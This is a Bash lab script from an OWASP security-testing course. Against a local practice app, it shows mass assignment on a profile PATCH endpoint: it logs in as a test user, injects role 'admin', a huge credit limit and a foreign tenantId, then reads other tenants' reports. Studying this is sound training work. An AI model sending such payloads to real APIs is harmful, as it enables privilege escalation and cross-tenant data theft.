#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 4 · Mass assignment pe PATCH /api/v1/profile: rol, tenant, limită de credit
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
# jwt_part <jwt> <1|2> → decodes the header (1) or the payload (2) locally (never paste tokens into online decoders)
jwt_part() { local s; s=$(printf '%s' "$1" | cut -d. -f"$2" | tr '_-' '/+'); while [ $(( ${#s} % 4 )) -ne 0 ]; do s="$s="; done; printf '%s' "$s" | base64 -d; echo; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"
R=$(mktemp)

step 'ALICE=$(login alice@alpha.finpulse.test '\''Alpha#2026'\'')'
step 'curl -s -w "\nHTTP %{http_code}\n" "$BASE/api/v1/profile" -H "Authorization: Bearer $ALICE"'
step 'curl -s -w "\nHTTP %{http_code}\n" -X PATCH "$BASE/api/v1/profile" -H "Authorization: Bearer $ALICE" -H '\''Content-Type: application/json'\'' -d '\''{"displayName":"Alice QA","role":"admin","creditLimit":999999}'\'''
step 'curl -s -w "\nHTTP %{http_code}\n" "$BASE/api/v1/profile" -H "Authorization: Bearer $ALICE"'
step 'ALICE2=$(login alice@alpha.finpulse.test '\''Alpha#2026'\''); jwt_part "$ALICE2" 2 | grep -oE '\''"(tid|role)":"[^"]+"'\'''
step 'curl -s -w "\nHTTP %{http_code}\n" -X PATCH "$BASE/api/v1/profile" -H "Authorization: Bearer $ALICE2" -H '\''Content-Type: application/json'\'' -d '\''{"tenantId":"t-beta"}'\'''
step 'ALICE3=$(login alice@alpha.finpulse.test '\''Alpha#2026'\''); curl -s "$BASE/api/v1/reports" -H "Authorization: Bearer $ALICE3" | grep -oE '\''"id":[0-9]+,"tenantId":"[a-z-]+"'\'''
rm -f "$R"
